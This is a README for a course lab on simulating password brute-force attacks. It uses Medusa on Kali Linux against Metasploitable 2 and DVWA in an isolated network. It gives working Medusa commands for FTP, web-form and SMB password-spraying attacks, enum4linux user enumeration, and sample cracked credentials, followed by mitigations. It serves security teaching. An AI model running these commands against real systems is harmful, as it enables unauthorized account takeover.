# Password Brute-Force Attacks with Medusa and Kali Linux

🌐 **Idioma / Language:** **English** · [Português](README.pt-BR.md)

Hands-on project for the challenge **"Simulating a Password Brute-Force Attack with Medusa and Kali Linux"** (DIO).
The goal is to build an isolated lab, simulate brute-force attacks against different services
(**FTP**, **web form / DVWA**, and **SMB with password spraying**) using **Medusa** on **Kali Linux**,
and document the tests along with mitigation measures.

> ⚠️ **Legal and ethical notice**
> All tests were performed in an **isolated, personal lab** (host-only network) against intentionally vulnerable
> machines (Metasploitable 2 / DVWA). Running brute-force attacks against third-party systems **without written
> authorization is a crime**. Use this material only for study in a controlled environment.

---

## Table of contents

- [Goal](#goal)
- [Lab environment](#lab-environment)
- [Tools used](#tools-used)
- [Concepts](#concepts)
- [Wordlists](#wordlists)
- [Scenario 1 — FTP brute force](#scenario-1--ftp-brute-force)
- [Scenario 2 — Web form (DVWA)](#scenario-2--web-form-dvwa)
- [Scenario 3 — SMB password spraying](#scenario-3--smb-password-spraying)
- [Mitigation measures](#mitigation-measures)
- [Takeaways](#takeaways)
- [Course recap (module theory)](#course-recap-module-theory)
- [References](#references)

---

## Goal

- Understand brute-force attacks across different services (FTP, Web, SMB).
- Use **Kali Linux** and **Medusa** for password auditing in a controlled environment.
- Document the technical process in a clear, reproducible way.
- Recognize common vulnerabilities and propose mitigation measures.

---

## Lab environment

Two virtual machines in **VirtualBox**, connected through a **Host-Only network**, isolated from the internet
and from the real network.

| VM | Role | Notes |
|---|---|---|
| **Kali Linux** | Attacker | Runs Nmap, Medusa, enum4linux, etc. |
| **Metasploitable 2** | Target | Intentionally vulnerable Linux (Rapid7); ships with DVWA |

```
┌──────────────────────┐        Host-Only network        ┌────────────────────────────┐
│      Kali Linux       │  192.168.56.x (isolated)        │      Metasploitable 2       │
│   (attacker)          │ ──────────────────────────────► │   (target) 192.168.56.101   │
│  Medusa / Nmap / ...  │                                 │   FTP · DVWA · SMB · ...     │
└──────────────────────┘                                 └────────────────────────────┘
```

**Default credentials used in the lab:**

- Metasploitable 2: `msfadmin` / `msfadmin` (others exist too, such as `user:user`, `service:service`)
- Kali Linux: `kali` / `kali`

Metasploitable 2 ships as a ready-made disk (`.vmdk`): in VirtualBox you just create a VM and point it to the
existing disk. Both VMs were placed on the same **Host-Only** adapter so they can talk to each other without any
external access.

---

## Tools used

| Tool | Purpose |
|---|---|
| **Medusa** | *Online* login brute-forcer — modular and parallel (FTP, HTTP, SMB, SSH, etc.) |
| **Nmap** | Host, port, and service-version discovery |
| **enum4linux** | Information enumeration over SMB (users, shares, groups) |
| **smbclient** | SMB client, used to validate the access obtained |
| **ftp** | FTP client, used to validate the access obtained |

---

## Concepts

**Brute force** is the automated attempt to discover a password by testing many combinations. It does not rely
on a software vulnerability, but on **weak passwords**. Variations:

- **Dictionary attack** — tests passwords from a *wordlist*.
- **Pure brute force** — tests every possible combination (unfeasible as the password grows).
- **Hybrid attack** — starts from a wordlist and applies variations (*mangling rules*) or merges lists
  (e.g. names + years).
- **Password spraying** — tests **a few** common passwords against **many** users, to **avoid account lockout**
  (the opposite of classic brute force).

---

## Wordlists

The tests used **small, targeted** lists — enough to find the lab's weak credentials without long runtimes:

| File | Content |
|---|---|
| `usuarios.txt` | Common users and Metasploitable default accounts |
| `senhas-pequena.txt` | Few passwords (the lab credentials + classic weak passwords) |
| `senhas-media.txt` | Real common passwords (dozens/hundreds) |
| `smb_users.txt` | Users obtained from SMB enumeration (see Scenario 3) |
| `senhas_spray.txt` | Few passwords for the spraying attack |

---

## Scenario 1 — FTP brute force

Direct attack against the **FTP service (port 21)** on Metasploitable.

**1. Test connectivity and recon the target**

```bash
ping -c 4 192.168.56.101
nmap -n -sV -p 21,22,80,139,445 192.168.56.101
```

> Note: the `-n` flag (no DNS resolution) was used to work around a crash bug in Nmap 7.991.

**2. Confirm the FTP service manually**

```bash
ftp 192.168.56.101
```

**3. Brute-force attack with Medusa**

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas-pequena.txt -M ftp -t 6 -f
```

| Flag | Meaning |
|---|---|
| `-h` | Target host |
| `-U` / `-P` | User list / password list |
| `-M ftp` | Service module (FTP) |
| `-t 6` | 6 parallel attempts |
| `-f` | Stop as soon as a valid login is found |

**4. Result**

Medusa reported an `ACCOUNT FOUND` with a valid credential. Validating the access:

```bash
ftp 192.168.56.101
# enter the discovered username and password
```

---

## Scenario 2 — Web form (DVWA)

Automating login attempts on **DVWA** (Damn Vulnerable Web Application), hosted on Metasploitable.

### Understanding the form's behavior

Using the **developer console (F12) → Network tab**, when submitting a login you can see:

- A **POST** request to `/dvwa/login.php`, with the `username`, `password`, and `Login` fields.
- Under **Request**, the attempt sent to the back end (username, password, and the Login button).
- The response comes back with status **302**.

Medusa uses the **response text** as its signal: it looks for the failure string (`Login failed`). If the
response **contains** the string, the login failed; if it **does not**, Medusa treats it as a success.

### Attack with Medusa

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas-pequena.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL:Login failed' -t 6
```

| Parameter | Meaning |
|---|---|
| `-M http` | HTTP module |
| `PAGE` | Target form page |
| `FORM` | Fields sent, with `^USER^` and `^PASS^` replaced from the wordlists |
| `FAIL` | Text that indicates a failed login |

To see the options the module accepts: `medusa -M http -q`.

### Result

The attack returned **SUCCESS**, and the first valid login confirmed was **user `user` / password `password`**:

```
ACCOUNT FOUND: [http] Host: 192.168.56.101 User: user Password: password [SUCCESS]
```

---

## Scenario 3 — SMB password spraying

Simulated scenario: the attacker **already gained internal network access** (for example, through phishing) and
discovered an **active SMB service**. The goal is to discover the system's users and test weak passwords
**discreetly**, without locking accounts — that is, **password spraying**.

> **SMB (Server Message Block)** is the protocol for file/printer sharing and authentication on networks. On
> Linux, its implementation is **Samba**. When misconfigured, it is a critical point of vulnerability.

**1. User enumeration with enum4linux (uses SMB)**

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
less enum4_output.txt
```

The **users** section of the report holds the targets. The discovered users were saved to `smb_users.txt`.

**2. Password spraying with Medusa (smbnt module)**

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

| Flag | Meaning |
|---|---|
| `-M smbnt` | SMB service module |
| `-t 2` | Few threads per host (discreet, to avoid locking accounts) |
| `-T 50` | Hosts tested in parallel |

**3. Result**

```
ACCOUNT FOUND: [smbnt] User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

**4. Validating the access**

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

The command listed the available **shares**, confirming the access is real.

---

## Mitigation measures

The flaws exploited above are prevented with basic security practices:

- **Strong, unique passwords** — defeat dictionary and spraying attacks; use a password manager.
- **Lockout after failed attempts** — temporarily block the account/IP after X failed logins.
- **Multi-factor authentication (MFA/2FA)** — even if the password leaks, the second factor is missing.
- **Log monitoring** — detect many failed logins (brute-force / spraying pattern).
- **Network segmentation** — limit how far an intruder on the internal network can reach.
- **Disable/limit exposed services** — don't leave FTP, SMB, etc. reachable when not needed.
- **Regular audits** — periodically review configurations and credentials.

> Security fails when **the basics are ignored**.

---

## Takeaways

- Brute force exploits **weak passwords**, not necessarily software flaws.
- Each service has its own Medusa module (`ftp`, `http`, `smbnt`, `ssh`, …) and its own behavior.
- For web forms, it is essential to understand **what the application returns** (status, redirect, and the
  failure text) before building the attack — it is this text (`FAIL`) that Medusa uses to decide success or
  failure.
- **Password spraying** is stealthier than classic brute force, since it avoids account lockout.
- **Enumeration** (enum4linux) is what makes spraying efficient: first find out *who* exists, then test a few
  passwords.

---

## Course recap (module theory)

A short recap of the theory covered in the module, which backed the hands-on part.

**Authentication protocols** — define how the system confirms identity and affect how exposed it is to brute
force:

- **Stateless** — sends credentials on every request; more vulnerable and rarely used.
- **Stateful** — login once, then a session identifier ("ticket"); the weak point is the initial login form
  (protected with CAPTCHA and 2FA).
- **Federated** — delegates authentication to a trusted provider ("sign in with Google"); one of the safest
  approaches.

**Types of brute-force attack:**

- **Dictionary** — tests passwords from a wordlist.
- **Pure brute force (permutation)** — tests every combination; unfeasible as the password grows
  (6 characters already yield ~50 billion possibilities).
- **Hybrid** — starts from a wordlist and applies *mangling rules* (variations like `senha` → `S3nha`) or merges
  lists (e.g. names + years); high success rate.
- **Password spraying** — a few common passwords against many users, to avoid lockout.

**Tools covered:**

- **Kali Linux** — pentest-focused distribution with the tools pre-installed.
- **Medusa** — *online* login brute-forcer, modular and parallel (the module's focus).
- **Hydra** — Medusa's equivalent, the best-known one.
- **Ncrack** — network authentication brute-forcer, made by the Nmap team.
- **John the Ripper** — *offline* password cracker (attacks hashes, not services).
- **WPScan** — security scanner for WordPress sites.
- **Patator** — multi-purpose brute-forcer in Python, highly configurable.

**Test environment** — a lab with Kali (attacker) and Metasploitable 2 (target) on an isolated host-only
network, using VirtualBox *snapshots* to restore the clean state between tests.

---

## References

- [Kali Linux – Official site](https://www.kali.org/)
- [Medusa – Documentation](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 – Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Nmap – Official manual](https://nmap.org/book/)
